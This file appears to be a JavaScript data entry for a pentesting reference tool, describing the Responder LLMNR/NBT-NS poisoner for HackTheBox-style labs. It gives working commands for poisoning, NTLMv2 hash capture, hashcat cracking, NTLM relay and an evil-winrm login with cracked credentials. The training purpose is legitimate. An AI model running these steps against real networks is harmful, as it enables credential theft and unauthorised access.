// NullPath Tool — Responder (Tier 1 Depth Upgrade)
import { ToolCategory, ToolTier, Difficulty, HTBFrequency, AttackPhase } from '../schema.js';
export default {
  id: 'responder', name: 'Responder', category: ToolCategory.SMB_WINDOWS, tier: ToolTier.TIER_1,
  platforms: ['Linux'], website: 'https://github.com/lgandx/Responder', github: 'https://github.com/lgandx/Responder',
  attackPhases: [AttackPhase.FOOTHOLD],
  whatItIs: {
    oneLiner: 'LLMNR/NBT-NS/mDNS poisoner — intercept Windows network authentication hashes.',
    longDescription: 'Responder is a LLMNR, NBT-NS, and mDNS poisoner. When Windows machines fail to resolve a hostname via DNS, they fall back to LLMNR/NBT-NS broadcast protocols. Responder listens for these broadcasts and responds with the attacker\'s IP, causing victims to send their NTLMv2 authentication hashes to the attacker. These hashes can then be cracked offline or relayed.',
    keyCapabilities: [
      'LLMNR poisoning', 'NBT-NS poisoning', 'mDNS poisoning', 'Rogue SMB/HTTP/FTP/LDAP server',
      'NTLMv1/v2 hash capture', 'WPAD proxy spoofing', 'Built-in hash logging',
      'Multi-relay support with ntlmrelayx',
    ],
  },
  installation: { methods: [{ platform: 'Kali', command: 'sudo apt install responder', notes: 'Pre-installed' }], verifyCommand: 'responder -h', requiredPrivileges: 'Root (binds to privileged ports)' },
  coreConcepts: [
    { name: 'Key Flags', items: [
      { flag: '-I', name: 'Interface', description: 'Network interface to listen on', difficulty: Difficulty.BEGINNER },
      { flag: '-w', name: 'WPAD', description: 'Enable WPAD rogue proxy server', difficulty: Difficulty.INTERMEDIATE },
      { flag: '-d', name: 'DHCP', description: 'Enable DHCP poisoning', difficulty: Difficulty.ADVANCED },
      { flag: '-F', name: 'Force WPAD Auth', description: 'Force NTLM auth for WPAD', difficulty: Difficulty.INTERMEDIATE },
      { flag: '-v', name: 'Verbose', description: 'Show verbose output', difficulty: Difficulty.BEGINNER },
      { flag: '-A', name: 'Analyze', description: 'Analyze mode — listen only, don\'t poison', difficulty: Difficulty.INTERMEDIATE },
    ]},
    { name: 'How It Works', items: [
      { flag: '1. Broadcast', name: 'Victim broadcasts', description: 'Windows machine can\'t resolve a name via DNS → broadcasts LLMNR/NBT-NS', difficulty: Difficulty.BEGINNER },
      { flag: '2. Poison', name: 'Responder answers', description: 'Responder responds: "That\'s me!" → victim sends auth to attacker', difficulty: Difficulty.BEGINNER },
      { flag: '3. Capture', name: 'Hash captured', description: 'NTLMv2 hash is logged → crack offline with hashcat -m 5600', difficulty: Difficulty.BEGINNER },
    ]},
  ],
  beginnerUsage: [
    { title: 'Basic LLMNR Poisoning', command: 'sudo responder -I tun0 -dwv', explanation: 'Listen on VPN interface, poison LLMNR/NBT-NS/DHCP broadcasts, verbose output. Wait for hashes.', output: '[+] Listening for events...\n[SMB] NTLMv2-SSP Client   : 10.10.10.x\n[SMB] NTLMv2-SSP Username : DOMAIN\\svc_admin\n[SMB] NTLMv2-SSP Hash     : svc_admin::DOMAIN:abc123...', nextStep: 'Copy the NTLMv2 hash → hashcat -m 5600 hash.txt rockyou.txt' },
    { title: 'Analyze Mode (Passive)', command: 'sudo responder -I tun0 -A', explanation: 'Listen-only mode. See what\'s broadcasting without poisoning. Good for initial recon.' },
  ],
  intermediateUsage: [
    { title: 'Crack Captured Hashes', command: 'hashcat -m 5600 Responder/logs/*.txt /usr/share/wordlists/rockyou.txt', explanation: 'Responder saves hashes in its logs directory. Crack all at once with hashcat.' },
    { title: 'Force WPAD Authentication', command: 'sudo responder -I tun0 -wFv', explanation: 'Serve a rogue WPAD proxy and force NTLM authentication. Catches more hashes from browser traffic.' },
    { title: 'NTLM Relay (with ntlmrelayx)', command: '# Turn off SMB and HTTP in Responder.conf first!\nsudo responder -I tun0 -dwv\n# In another terminal:\nntlmrelayx.py -tf targets.txt -smb2support', explanation: 'Instead of capturing hashes, relay them to another machine for instant access. More powerful than cracking.', caveats: ['Must disable SMB and HTTP in /etc/responder/Responder.conf', 'Target must NOT have SMB signing enabled'] },
  ],
  htbRecipes: [
    { name: 'Responder → Hashcat → Foothold', frequency: HTBFrequency.COMMON, difficulty: Difficulty.BEGINNER, commands: [
      { step: 1, command: 'sudo responder -I tun0 -dwv', description: 'Start Responder poisoning' },
      { step: 2, command: 'Trigger LLMNR (browse to non-existent share, trigger SSRF, etc.)', description: 'Force the target to authenticate' },
      { step: 3, command: 'hashcat -m 5600 hash.txt /usr/share/wordlists/rockyou.txt', description: 'Crack NTLMv2 hash offline' },
      { step: 4, command: 'evil-winrm -i 10.10.10.x -u user -p cracked_password', description: 'Login with cracked creds' },
    ], seenIn: ['HTB Intelligence', 'HTB Timelapse'] },
  ],
  commonMistakes: [
    { mistake: 'Running Responder without root', why: 'Responder needs to bind to ports 80, 445, etc. Fails without root.', fix: 'Always run with sudo.' },
    { mistake: 'Not disabling SMB/HTTP for relay attacks', why: 'Responder\'s built-in servers conflict with ntlmrelayx.', fix: 'Edit /etc/responder/Responder.conf: set SMB = Off, HTTP = Off before relaying.' },
    { mistake: 'Using on networks with SMB signing', why: 'Relay attacks fail when SMB signing is required.', fix: 'Check with: crackmapexec smb target --gen-relay-list targets.txt' },
  ],
  seeAlso: { tools: ['crackmapexec', 'hashcat', 'impacket-psexec', 'evil-winrm', 'ntlmrelayx'], technologies: [], externalLinks: [] },
};
